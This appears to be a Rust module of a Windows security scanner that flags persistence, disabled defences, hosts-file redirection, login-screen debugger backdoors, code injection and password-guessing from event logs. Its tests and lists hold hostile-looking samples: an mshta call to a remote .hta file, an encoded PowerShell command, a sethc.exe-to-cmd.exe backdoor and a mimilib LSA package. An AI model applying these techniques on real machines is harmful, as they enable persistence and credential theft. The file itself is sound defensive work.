//! What starts by itself on Windows, and settings attackers change to stay or to blind the
//! defence. The deep scan collects the entries; the judging here only reads them, so it is tested
//! on every system

use std::collections::BTreeMap;
use std::fmt::Write;

use crate::security::authlog::{AuthLogReport, FailedSource, Login};
use crate::security::findings::{Category, Finding, Severity};
use crate::security::trust::Trust;
use crate::security::win::commands;
use crate::security::win::parse::{Event, file_name};
use crate::security::win::rules::{lower, odd_folder, user_writable};

/// Something that gets started without anybody clicking on it
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Entry {
    /// `run key`, `service`, `driver`, `task`...
    pub kind: &'static str,
    /// Registry key or file it is written in
    pub location: String,
    pub name: String,
    pub command: String,
    /// The file that gets to run
    pub file: String,
    pub trust: Trust,
    /// Days since that file was last changed. `None` when it is not there
    pub age_days: Option<u64>,
    pub mitre: &'static str,
}

/// Scripts have no signature worth checking and are easy to change
fn is_script(file: &str) -> bool {
    let f = file_name(file);
    [
        ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".ps1", ".bat", ".cmd", ".py", ".pyw",
        ".pl", ".rb",
    ]
    .iter()
    .any(|e| f.ends_with(e))
}

/// The worst that can be said about an entry
#[allow(clippy::case_sensitive_file_extension_comparisons)] // file_name is lower case
pub fn judge(e: &Entry) -> Option<Finding> {
    let found = |sev, title: String, why: String, mitre| {
        Some(Finding::new(
            format!(
                "autostart:{}:{}:{}",
                e.kind,
                lower(&e.location),
                e.name.to_lowercase()
            ),
            sev,
            Category::Persistence,
            title,
            format!(
                "{} \"{}\" in {} starts {}: {why}",
                e.kind, e.name, e.location, e.command
            ),
            mitre,
            None,
        ))
    };
    if let Some(v) = commands::judge(&e.command) {
        return found(
            v.severity,
            format!("Starts by itself and {}", v.reason),
            v.reason.to_string(),
            v.mitre,
        );
    }
    let sig = e.trust.label();
    if e.kind == "driver" {
        return e
            .trust
            .is_bad()
            .then(|| {
                found(
                    Severity::High,
                    "Driver without a valid signature".to_string(),
                    format!("drivers control the whole computer. Signature: {sig}"),
                    "T1014",
                )
            })
            .flatten();
    }
    if let Trust::Invalid(why) = &e.trust
        && why.contains("changed")
    {
        return found(
            Severity::High,
            "Changed program starts by itself".to_string(),
            why.clone(),
            e.mitre,
        );
    }
    // a shortcut that leads to no file starts nothing
    if e.trust.is_signed() || file_name(&e.file).ends_with(".lnk") {
        return None;
    }
    if let Some(what) = odd_folder(&e.file) {
        return found(
            Severity::High,
            format!("Starts by itself from {what}"),
            format!("nothing should be installed there. Signature: {sig}"),
            e.mitre,
        );
    }
    let writable = user_writable(&e.file);
    if writable && is_script(&e.file) {
        return found(
            Severity::Medium,
            "Script in a user folder starts by itself".to_string(),
            "any program of the user can change it".to_string(),
            e.mitre,
        );
    }
    let recent = e.age_days.is_some_and(|d| d < 7);
    match (e.trust.is_bad(), writable, recent) {
        (true, true, _) => found(
            Severity::Medium,
            "Unsigned program in a user folder starts by itself".to_string(),
            format!("signature: {sig}"),
            e.mitre,
        ),
        (true, false, true) => found(
            Severity::Low,
            "New unsigned program starts by itself".to_string(),
            format!("it was changed in the last week. Signature: {sig}"),
            e.mitre,
        ),
        _ => None,
    }
}

/// Settings read from the registry, by a short name
#[derive(Debug, Clone, Default)]
pub struct Settings(pub BTreeMap<&'static str, String>);

impl Settings {
    fn text(&self, k: &str) -> &str {
        self.0.get(k).map_or("", |v| v.trim())
    }

    fn is(&self, k: &str, v: &str) -> bool {
        self.0.get(k).is_some_and(|x| x.trim() == v)
    }
}

/// One yes-or-no setting: name, bad value, then what it means
type Switch = (
    &'static str,
    &'static str,
    Severity,
    Category,
    &'static str,
    &'static str,
    &'static str,
);

const SWITCHES: &[Switch] = &[
    (
        "WDigest",
        "1",
        Severity::High,
        Category::Integrity,
        "Windows keeps passwords readable in memory",
        "WDigest is set to keep them. Password thieves turn this on and wait for the next login",
        "T1112",
    ),
    (
        "EnableLUA",
        "0",
        Severity::Medium,
        Category::Integrity,
        "The administrator prompt is switched off",
        "every program you start gets full rights without asking (UAC, EnableLUA is 0)",
        "T1548.002",
    ),
    (
        "PolicyDefenderOff",
        "1",
        Severity::High,
        Category::Integrity,
        "Microsoft Defender is switched off by a policy",
        "a policy turns the virus scanner off. Malware sets it, and so do some tweaking tools",
        "T1562.001",
    ),
    (
        "PolicyRealtimeOff",
        "1",
        Severity::High,
        Category::Integrity,
        "Virus protection is switched off by a policy",
        "a policy turns the live protection of Defender off",
        "T1562.001",
    ),
    (
        "RealtimeOff",
        "1",
        Severity::Medium,
        Category::Integrity,
        "Live virus protection is off",
        "Defender does not check files when they are opened",
        "T1562.001",
    ),
    (
        "FirewallPrivate",
        "0",
        Severity::Medium,
        Category::Network,
        "The firewall is off for private networks",
        "everybody on your home or work network reaches all open ports",
        "T1562.004",
    ),
    (
        "FirewallPublic",
        "0",
        Severity::Medium,
        Category::Network,
        "The firewall is off for public networks",
        "everybody on the same Wi-Fi reaches all open ports",
        "T1562.004",
    ),
    (
        "SMB1",
        "1",
        Severity::Medium,
        Category::Network,
        "The outdated file sharing protocol SMB 1 is on",
        "worms like WannaCry spread through it. Nothing current needs it",
        "T1210",
    ),
    (
        "RemoteDesktop",
        "0",
        Severity::Info,
        Category::Network,
        "Remote Desktop is on",
        "others can log in over the network if they know a password. Turn it off if you do not use it",
        "T1021.001",
    ),
];

const LSA_KNOWN: &[&str] = &[
    "",
    "kerberos",
    "msv1_0",
    "schannel",
    "wdigest",
    "tspkg",
    "pku2u",
    "cloudap",
    "livessp",
    "negoexts",
    "negoextender",
    "scecli",
    "rassfm",
    "msoidssp",
    "sfapm",
];

/// Names of update servers and security vendors, which malware makes unreachable
const DEFENDERS: &[&str] = &[
    "windowsupdate",
    "update.microsoft",
    "defender",
    "wdcp.microsoft",
    "smartscreen",
    "virustotal",
    "kaspersky",
    "malwarebytes",
    "bitdefender",
    "eset.com",
    "avast",
    "avg.com",
    "mcafee",
    "symantec",
    "norton",
    "sophos",
    "trendmicro",
    "f-secure",
    "drweb",
    "avira",
    "clamav",
    "hybrid-analysis",
];

#[allow(clippy::too_many_lines)]
pub fn judge_settings(s: &Settings, hosts: &[(String, String)]) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut add = |id: String, sev, cat, title: String, detail: String, mitre| {
        out.push(Finding::new(
            format!("setting:{id}"),
            sev,
            cat,
            title,
            detail,
            mitre,
            None,
        ));
    };
    for (key, bad, sev, cat, title, detail, mitre) in SWITCHES {
        if s.is(key, bad) {
            add(
                (*key).to_string(),
                *sev,
                *cat,
                (*title).to_string(),
                (*detail).to_string(),
                mitre,
            );
        }
    }
    let shell = s.text("Shell").to_lowercase();
    if !shell.is_empty() && file_name(&shell) != "explorer.exe" || shell.contains(',') {
        add(
            "Shell".into(),
            Severity::High,
            Category::Persistence,
            "The desktop is started by another program".into(),
            format!(
                "Winlogon starts \"{}\" at login instead of explorer.exe",
                s.text("Shell")
            ),
            "T1547.004",
        );
    }
    let init = s.text("Userinit").to_lowercase();
    let more: Vec<&str> = init
        .split(',')
        .map(str::trim)
        .filter(|p| {
            !p.is_empty() && !p.ends_with(r"\system32\userinit.exe") && *p != "userinit.exe"
        })
        .collect();
    if !more.is_empty() {
        add(
            "Userinit".into(),
            Severity::High,
            Category::Persistence,
            "An extra program starts at every login".into(),
            format!("Winlogon Userinit also starts {}", more.join(", ")),
            "T1547.004",
        );
    }
    if s.is("LoadAppInit", "1") && !s.text("AppInit").is_empty() {
        add(
            "AppInit".into(),
            Severity::High,
            Category::Persistence,
            "A library is loaded into every program (AppInit_DLLs)".into(),
            s.text("AppInit").to_string(),
            "T1546.010",
        );
    }
    if !s.text("AppCert").is_empty() {
        add(
            "AppCert".into(),
            Severity::High,
            Category::Persistence,
            "A library is loaded whenever a program starts (AppCertDlls)".into(),
            s.text("AppCert").to_string(),
            "T1546.009",
        );
    }
    let boot = s.text("BootExecute");
    let odd: Vec<&str> = boot
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.to_lowercase().starts_with("autocheck autochk"))
        .collect();
    if !odd.is_empty() {
        add(
            "BootExecute".into(),
            Severity::High,
            Category::Persistence,
            "A program starts before Windows does (BootExecute)".into(),
            odd.join(", "),
            "T1547",
        );
    }
    for (key, what) in [
        ("LsaSecurity", "Security Packages"),
        ("LsaAuth", "Authentication Packages"),
        ("LsaNotify", "Notification Packages"),
    ] {
        let odd: Vec<&str> = s
            .text(key)
            .lines()
            .map(|l| l.trim().trim_matches('"'))
            .filter(|l| !LSA_KNOWN.contains(&l.to_lowercase().trim_end_matches(".dll")))
            .collect();
        if !odd.is_empty() {
            add(
                key.into(),
                Severity::High,
                Category::Persistence,
                "An unknown library sees every login".into(),
                format!(
                    "LSA {what} loads {}. A library there can read passwords",
                    odd.join(", ")
                ),
                "T1547.005",
            );
        }
    }
    let logon = s.text("LogonScript");
    if !logon.is_empty() {
        add(
            "LogonScript".into(),
            Severity::High,
            Category::Persistence,
            "A hidden logon script runs at every login".into(),
            format!("UserInitMprLogonScript starts {logon}"),
            "T1037.001",
        );
    }
    let saver = lower(s.text("Screensaver"));
    if !saver.is_empty() && !saver.contains(r"\windows\system32\") && saver.contains('\\') {
        add(
            "Screensaver".into(),
            Severity::Medium,
            Category::Persistence,
            "The screensaver is not from Windows".into(),
            format!("{saver} starts whenever the computer is idle"),
            "T1546.002",
        );
    }
    if !s.text("OfficeTest").is_empty() {
        add(
            "OfficeTest".into(),
            Severity::High,
            Category::Persistence,
            "A library is loaded into every Office program".into(),
            format!(
                "the undocumented key \"Office test\" loads {}",
                s.text("OfficeTest")
            ),
            "T1137.002",
        );
    }

    let blocked = |ip: &str| matches!(ip, "0.0.0.0" | "127.0.0.1" | "::1" | "::");
    let cut: Vec<&str> = hosts
        .iter()
        .filter(|(_, n)| DEFENDERS.iter().any(|d| n.contains(d)))
        .map(|(_, n)| n.as_str())
        .collect();
    if !cut.is_empty() {
        add(
            "hosts-defenders".into(),
            Severity::High,
            Category::Integrity,
            "Update or security servers are redirected".into(),
            format!(
                "the hosts file sends {} elsewhere, so updates and virus scanners cannot reach them",
                list(&cut)
            ),
            "T1562.001",
        );
    }
    let moved: Vec<String> = hosts
        .iter()
        .filter(|(ip, n)| {
            !blocked(ip) && n.contains('.') && !is_private_text(ip) && !cut.contains(&n.as_str())
        })
        .map(|(ip, n)| format!("{n} to {ip}"))
        .collect();
    if !moved.is_empty() {
        let names: Vec<&str> = moved.iter().map(String::as_str).collect();
        add(
            "hosts-moved".into(),
            Severity::Medium,
            Category::Network,
            "Websites are redirected by the hosts file".into(),
            format!("it sends {}", list(&names)),
            "T1565.001",
        );
    }
    out
}

fn list(names: &[&str]) -> String {
    let mut s = names.iter().take(6).copied().collect::<Vec<_>>().join(", ");
    if names.len() > 6 {
        let _ = write!(s, " and {} more", names.len() - 6);
    }
    s
}

fn is_private_text(ip: &str) -> bool {
    use crate::security::sockets::AddrScope;
    ip.parse()
        .is_ok_and(|ip| AddrScope::of(ip) != AddrScope::Public)
}

/// Programs that open from the login screen or with a key, where a debugger gives full control
/// without logging in
const LOGIN_TOOLS: &[&str] = &[
    "sethc.exe",
    "utilman.exe",
    "osk.exe",
    "magnify.exe",
    "narrator.exe",
    "displayswitch.exe",
    "atbroker.exe",
];

/// "Debugger" registered for a program: Windows starts it in place of the program
pub fn judge_debugger(program: &str, debugger: &str) -> Option<Finding> {
    let name = file_name(program);
    let login = LOGIN_TOOLS.contains(&name.as_str());
    let known = ["procexp", "vsjitdebugger", "windbg", "drwtsn", "gflags"]
        .iter()
        .any(|k| debugger.to_lowercase().contains(k));
    if known && !login {
        return None;
    }
    Some(Finding::new(
        format!("ifeo:{name}"),
        if login {
            Severity::Critical
        } else {
            Severity::High
        },
        Category::Persistence,
        if login {
            "Back door on the login screen".to_string()
        } else {
            format!("{name} is replaced by another program")
        },
        format!("Windows starts \"{debugger}\" whenever {name} is opened"),
        if login { "T1546.008" } else { "T1546.012" },
        None,
    ))
}

/// Folders, files and programs that Defender is told not to look at
pub fn judge_exclusions(list: &[String]) -> Vec<Finding> {
    // what lies inside another excluded folder adds nothing
    let inside = |x: &str| {
        list.iter().map(|o| lower(o)).any(|o| {
            let folder = format!("{}\\", o.trim_end_matches('\\'));
            o.contains(':')
                && x.starts_with(&folder)
                && x.trim_end_matches('\\') != o.trim_end_matches('\\')
        })
    };
    list.iter()
        .filter(|x| !inside(&lower(x)))
        .filter_map(|x| {
            let l = lower(x);
            let wide = l.len() <= 3
                || odd_folder(&format!(r"{l}\")).is_some()
                || matches!(
                    l.trim_start_matches('.'),
                    "exe" | "dll" | "ps1" | "vbs" | "js" | "bat"
                )
                || [
                    r":\windows",
                    r":\users",
                    r":\programdata",
                    r":\program files",
                ]
                .iter()
                .any(|e| l.trim_end_matches('\\').ends_with(e))
                || matches!(
                    file_name(&l).as_str(),
                    "powershell.exe"
                        | "cmd.exe"
                        | "rundll32.exe"
                        | "wscript.exe"
                        | "mshta.exe"
                        | "regsvr32.exe"
                );
            wide.then(|| {
                Finding::new(
                    format!("defender-exclusion:{l}"),
                    Severity::High,
                    Category::Integrity,
                    "The virus scanner is told to look away",
                    format!("Microsoft Defender skips {x}, a place malware runs from"),
                    "T1562.001",
                    None,
                )
            })
        })
        .collect()
}

/// Threads of a process that started in memory no file belongs to
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Injected {
    pub pid: u32,
    pub name: String,
    pub threads: usize,
    pub address: u64,
    /// Some of that memory can be written and run at the same time
    pub writable: bool,
}

/// Tools that put their code into every program on purpose, to change how Windows looks or works
const INJECTORS: &[&str] = &[
    "windhawk.exe",
    "explorerpatcher.exe",
    "startallbackcfg.exe",
    "rtss.exe",
    "nahimicsvc64.exe",
    "autohotkey64.exe",
];

/// One finding for each process. When the same pattern is in many of them, a single program did it
/// everywhere, so these become one finding and only what differs is listed by itself
pub fn judge_injected(mut all: Vec<Injected>, running: &[String]) -> Vec<Finding> {
    const MANY: usize = 6;
    all.sort_by_key(|i| i.pid);
    let mut counts: BTreeMap<(usize, bool), usize> = BTreeMap::new();
    for i in &all {
        *counts.entry((i.threads, i.writable)).or_default() += 1;
    }
    let usual = counts
        .into_iter()
        .max_by_key(|(_, n)| *n)
        .filter(|(_, n)| *n >= MANY)
        .map(|(k, _)| k);
    let mut out = Vec::new();
    let (same, single): (Vec<_>, Vec<_>) = all
        .into_iter()
        .partition(|i| Some((i.threads, i.writable)) == usual);
    if !same.is_empty() {
        let known = INJECTORS.iter().find(|n| running.iter().any(|r| r == *n));
        let names: Vec<String> = same
            .iter()
            .map(|i| format!("{} ({})", i.name, i.pid))
            .collect();
        let names: Vec<&str> = names.iter().map(String::as_str).collect();
        out.push(Finding::new(
            "injected-everywhere",
            match (known, usual) {
                (Some(_), _) => Severity::Low,
                (None, Some((_, true))) => Severity::High,
                _ => Severity::Medium,
            },
            Category::Process,
            format!("Something puts code into {} programs", same.len()),
            format!(
                "each has {} thread(s) that started in memory no file belongs to: {}. {}",
                same[0].threads,
                list(&names),
                known.map_or_else(
                    || "Virus scanners and tools that change how Windows looks do this, and so does malware".to_string(),
                    |k| format!("{k} is running, which does this on purpose")
                )
            ),
            "T1055",
            None,
        ));
    }
    out.extend(single.into_iter().map(|i| {
        Finding::new(
            format!("injected:pid:{}", i.pid),
            if i.writable { Severity::High } else { Severity::Medium },
            Category::Process,
            "Code without a file runs inside a program",
            format!(
                "{} (pid {}) has {} thread(s) that started in memory no file belongs to (0x{:x}). Injected malware looks like this. Copy protection of games and virus scanners can too",
                i.name, i.pid, i.threads, i.address
            ),
            "T1055",
            Some(i.pid),
        )
    }));
    out
}

/// Permanent WMI subscriptions run a command on an event. Windows itself has none of these
pub fn judge_wmi(consumers: &[(String, String)]) -> Vec<Finding> {
    consumers
        .iter()
        .map(|(name, what)| {
            Finding::new(
                format!("wmi:{}", name.to_lowercase()),
                Severity::High,
                Category::Persistence,
                "Hidden autostart through WMI",
                format!("the subscription \"{name}\" runs {what}"),
                "T1546.003",
                None,
            )
        })
        .collect()
}

/// Logins over the network from the security log
pub fn logins(events: &[Event]) -> AuthLogReport {
    let mut r = AuthLogReport::default();
    // the log comes newest first
    for e in events.iter().rev() {
        let from = e.get("IpAddress");
        let user = e.get("TargetUserName");
        if from.is_empty()
            || matches!(from, "-" | "127.0.0.1" | "::1")
            || user.ends_with('$')
            || user.is_empty()
        {
            continue;
        }
        let method = match e.get("LogonType") {
            "10" | "7" => "Remote Desktop",
            "3" => "network",
            "8" => "network, password in clear text",
            _ => "remote",
        };
        match e.id {
            4625 => {
                let f = r
                    .failures
                    .entry(from.to_string())
                    .or_insert_with(FailedSource::default);
                f.attempts += 1;
                f.users.insert(user.to_string());
                f.last_time.clone_from(&e.time);
            }
            4624 if user != "ANONYMOUS LOGON" => r.logins.push(Login {
                time: e.time.clone(),
                user: user.to_string(),
                from: from.to_string(),
                method: method.to_string(),
            }),
            _ => {}
        }
    }
    r
}

pub fn judge_logins(r: &AuthLogReport) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut guessing: Vec<_> = r
        .failures
        .iter()
        .filter(|(_, f)| f.attempts >= 10)
        .collect();
    guessing.sort_by_key(|(_, f)| std::cmp::Reverse(f.attempts));
    if !guessing.is_empty() {
        let who: Vec<String> = guessing
            .iter()
            .take(5)
            .map(|(ip, f)| format!("{ip} ({} attempts, last {})", f.attempts, f.last_time))
            .collect();
        out.push(Finding::new(
            "logon-bruteforce",
            Severity::Medium,
            Category::Network,
            "Somebody guesses passwords of this computer",
            format!(
                "{} address(es) failed to log in over the network: {}",
                guessing.len(),
                who.join("; ")
            ),
            "T1110.001",
            None,
        ));
    }
    for l in &r.logins {
        let failed = r.failures.get(&l.from).map_or(0, |f| f.attempts);
        if failed >= 5 {
            out.push(Finding::new(
                format!("logon-after-guessing:{}:{}", l.from, l.user.to_lowercase()),
                Severity::High,
                Category::Network,
                "Login succeeded from an address that was guessing passwords",
                format!(
                    "{} logged in as {} at {} ({}) after {failed} failed attempts. Change the password and check what it did",
                    l.from, l.user, l.time, l.method
                ),
                "T1110.001",
                None,
            ));
        }
    }
    out.dedup_by(|a, b| a.id == b.id);
    out
}

/// Events that tell about an attack on their own
pub fn judge_events(events: &[Event]) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    for e in events {
        let f = match e.id {
            1102 | 104 => Finding::new(
                format!("log-cleared:{}", e.time),
                Severity::High,
                Category::Integrity,
                "An event log was erased",
                format!("at {}. Attackers do this to remove their traces", e.time),
                "T1070.001",
                None,
            ),
            1116 | 1117 => {
                let name = e.get("Threat Name");
                let path = e.get("Path");
                Finding::new(
                    format!("defender:{}:{}", name.to_lowercase(), lower(path)),
                    Severity::High,
                    Category::Process,
                    "Microsoft Defender found malware",
                    format!(
                        "{name} in {path}, at {}. Action: {}",
                        e.time,
                        e.get("Action Name")
                    ),
                    "T1204",
                    None,
                )
            }
            7045 => {
                let (name, path) = (e.get("ServiceName"), e.get("ImagePath"));
                let odd = commands::judge(path).is_some()
                    || odd_folder(path).is_some()
                    || path.to_lowercase().contains("%comspec%")
                    || file_name(path).starts_with("psexesvc");
                if !odd {
                    continue;
                }
                Finding::new(
                    format!("service-installed:{}:{}", name.to_lowercase(), e.time),
                    Severity::High,
                    Category::Persistence,
                    "A suspicious service was installed",
                    format!("\"{name}\" at {}: {path}", e.time),
                    "T1543.003",
                    None,
                )
            }
            _ => continue,
        };
        if !out.iter().any(|o| o.id == f.id) {
            out.push(f);
        }
    }
    out
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::similar_names,
    clippy::too_many_lines,
    clippy::assert_is_empty,
    clippy::many_single_char_names,
    clippy::items_after_statements
)]
mod tests {
    use super::*;

    fn entry(command: &str, file: &str, trust: Trust) -> Entry {
        Entry {
            kind: "run key",
            location: r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run".into(),
            name: "X".into(),
            command: command.into(),
            file: file.into(),
            trust,
            age_days: Some(100),
            mitre: "T1547.001",
        }
    }

    fn sev(e: &Entry) -> Option<Severity> {
        judge(e).map(|f| f.severity)
    }

    #[test]
    fn test_autostart_entries() {
        let app = r"C:\Program Files\App\a.exe";
        assert_eq!(sev(&entry(app, app, Trust::Signed("V".into()))), None);
        assert_eq!(sev(&entry(app, app, Trust::Unsigned)), None);
        assert_eq!(
            sev(&Entry {
                age_days: Some(1),
                ..entry(app, app, Trust::Unsigned)
            }),
            Some(Severity::Low)
        );
        let user = r"C:\Users\me\AppData\Roaming\a.exe";
        assert_eq!(
            sev(&entry(user, user, Trust::Unsigned)),
            Some(Severity::Medium)
        );
        assert_eq!(
            sev(&entry(user, user, Trust::Signed("Discord Inc.".into()))),
            None
        );
        let temp = r"C:\Users\me\AppData\Local\Temp\a.exe";
        assert_eq!(
            sev(&entry(temp, temp, Trust::Unsigned)),
            Some(Severity::High)
        );
        let vbs = r"C:\Users\me\a.vbs";
        assert_eq!(
            sev(&entry(
                "wscript.exe C:\\Users\\me\\a.vbs",
                vbs,
                Trust::Unknown
            )),
            Some(Severity::Medium)
        );
        assert_eq!(
            sev(&entry(
                "mshta http://x/a.hta",
                "mshta.exe",
                Trust::Signed("Microsoft".into())
            )),
            Some(Severity::High)
        );
        let py = r"C:\Users\me\a.py";
        let f = judge(&entry(
            r#"pythonw.exe "C:\Users\me\a.py""#,
            py,
            Trust::Unsigned,
        ))
        .unwrap();
        assert!(f.title.starts_with("Script"), "{}", f.title);
        assert_eq!(
            sev(&entry(
                r"C:\ProgramData\x.lnk",
                r"C:\ProgramData\x.lnk",
                Trust::Unsigned
            )),
            None
        );
        let driver = Entry {
            kind: "driver",
            ..entry(r"C:\x.sys", r"C:\x.sys", Trust::Unsigned)
        };
        assert_eq!(sev(&driver), Some(Severity::High));
        assert_eq!(
            sev(&Entry {
                trust: Trust::Unknown,
                ..driver
            }),
            None
        );
    }

    #[test]
    fn test_settings() {
        let of = |pairs: &[(&'static str, &str)]| {
            let s = Settings(pairs.iter().map(|(k, v)| (*k, (*v).to_string())).collect());
            judge_settings(&s, &[])
                .into_iter()
                .map(|f| f.id)
                .collect::<Vec<_>>()
        };
        assert_eq!(
            of(&[
                ("Shell", "explorer.exe"),
                ("Userinit", r"C:\Windows\system32\userinit.exe,"),
                ("BootExecute", "autocheck autochk *"),
                ("LsaSecurity", "\"\""),
                ("LsaAuth", "msv1_0"),
                ("LsaNotify", "scecli"),
                ("WDigest", "0"),
                ("EnableLUA", "1"),
                ("RemoteDesktop", "1"),
                ("LoadAppInit", "0"),
                ("AppInit", "x.dll"),
                ("Screensaver", r"C:\Windows\system32\Bubbles.scr"),
            ]),
            Vec::<String>::new()
        );
        assert_eq!(
            of(&[("Shell", "explorer.exe, evil.exe")]),
            ["setting:Shell"]
        );
        assert_eq!(of(&[("Shell", r"C:\x\evil.exe")]), ["setting:Shell"]);
        assert_eq!(
            of(&[("Userinit", r"C:\Windows\system32\userinit.exe,C:\x\e.exe")]),
            ["setting:Userinit"]
        );
        assert_eq!(
            of(&[("LsaSecurity", "kerberos\nmimilib")]),
            ["setting:LsaSecurity"]
        );
        assert_eq!(
            of(&[("WDigest", "1"), ("EnableLUA", "0")]),
            ["setting:WDigest", "setting:EnableLUA"]
        );
        assert_eq!(
            of(&[("LoadAppInit", "1"), ("AppInit", "x.dll")]),
            ["setting:AppInit"]
        );
    }

    #[test]
    fn test_hosts_debuggers_exclusions() {
        let h = |v: &[(&str, &str)]| {
            let v: Vec<(String, String)> =
                v.iter().map(|(a, b)| ((*a).into(), (*b).into())).collect();
            judge_settings(&Settings::default(), &v)
                .into_iter()
                .map(|f| f.id)
                .collect::<Vec<_>>()
        };
        assert!(
            h(&[
                ("127.0.0.1", "localhost"),
                ("0.0.0.0", "ads.example.com"),
                ("192.168.1.5", "nas.example.com")
            ])
            .is_empty()
        );
        assert_eq!(
            h(&[("127.0.0.1", "www.virustotal.com")]),
            ["setting:hosts-defenders"]
        );
        assert_eq!(
            h(&[("203.0.113.5", "bank.example.com")]),
            ["setting:hosts-moved"]
        );
        assert_eq!(
            judge_debugger("sethc.exe", "cmd.exe").unwrap().severity,
            Severity::Critical
        );
        assert_eq!(
            judge_debugger("chrome.exe", r"C:\x.exe").unwrap().mitre,
            "T1546.012"
        );
        assert_eq!(
            judge_debugger("taskmgr.exe", r"C:\Tools\PROCEXP64.EXE"),
            None
        );
        let x: Vec<String> = [
            r"C:\",
            r"C:\Users\Public",
            ".exe",
            r"D:\Games\Steam",
            "powershell.exe",
        ]
        .map(String::from)
        .to_vec();
        // the drive covers the folder below it
        assert_eq!(judge_exclusions(&x).len(), 3);
        assert_eq!(judge_exclusions(&x[1..]).len(), 3);
        assert_eq!(judge_exclusions(&[r"D:\Games\Steam".to_string()]), []);
        let w = judge_wmi(&[("Updater".into(), "powershell -enc AAAA".into())]);
        assert_eq!((w[0].severity, w[0].mitre), (Severity::High, "T1546.003"));
    }

    #[test]
    fn test_injected_code_is_grouped() {
        let i = |pid, threads, writable| Injected {
            pid,
            name: "a.exe".into(),
            threads,
            address: 0x1000,
            writable,
        };
        let seen = |all: Vec<Injected>, running: &[&str]| {
            let running: Vec<String> = running.iter().map(|r| (*r).to_string()).collect();
            judge_injected(all, &running)
                .into_iter()
                .map(|f| (f.id, f.severity))
                .collect::<Vec<_>>()
        };
        assert_eq!(
            seen(vec![i(8, 1, true), i(4, 1, false)], &[]),
            [
                ("injected:pid:4".into(), Severity::Medium),
                ("injected:pid:8".into(), Severity::High)
            ]
        );
        // the one that differs from the crowd must stay visible
        let mut crowd: Vec<_> = (0..40).map(|n| i(100 + n, 1, false)).collect();
        crowd.push(i(9, 3, true));
        let all: (String, Severity) = ("injected-everywhere".into(), Severity::Low);
        assert_eq!(
            seen(crowd.clone(), &["windhawk.exe"]),
            [all, ("injected:pid:9".into(), Severity::High)]
        );
        assert_eq!(seen(crowd, &[])[0].1, Severity::Medium);
        assert_eq!(seen(vec![], &[]), []);
    }

    #[test]
    fn test_logins_and_events() {
        let ev = |id, ip: &str, user: &str| Event {
            id,
            time: "2026-12-20 10:00:00".into(),
            data: vec![
                ("IpAddress".into(), ip.into()),
                ("TargetUserName".into(), user.into()),
                ("LogonType".into(), "10".into()),
            ],
        };
        // newest first
        let mut log = vec![
            ev(4624, "203.0.113.5", "admin"),
            ev(4624, "192.168.1.2", "me"),
            ev(4624, "-", "SYSTEM"),
        ];
        log.extend((0..12).map(|_| ev(4625, "203.0.113.5", "admin")));
        let r = logins(&log);
        assert_eq!(
            (r.logins.len(), r.failures["203.0.113.5"].attempts),
            (2, 12)
        );
        let ids: Vec<String> = judge_logins(&r).into_iter().map(|f| f.id).collect();
        assert_eq!(
            ids,
            ["logon-bruteforce", "logon-after-guessing:203.0.113.5:admin"]
        );

        let service = |path: &str| Event {
            id: 7045,
            time: "t".into(),
            data: vec![
                ("ServiceName".into(), "s".into()),
                ("ImagePath".into(), path.into()),
            ],
        };
        let cleared = Event {
            id: 1102,
            time: "t".into(),
            data: vec![],
        };
        let f = judge_events(&[
            service(r"C:\Program Files\A\a.exe"),
            service(r"%COMSPEC% /c echo x > \\.\pipe\a"),
            cleared,
        ]);
        assert_eq!(
            f.iter().map(|f| f.mitre).collect::<Vec<_>>(),
            ["T1543.003", "T1070.001"]
        );
    }
}
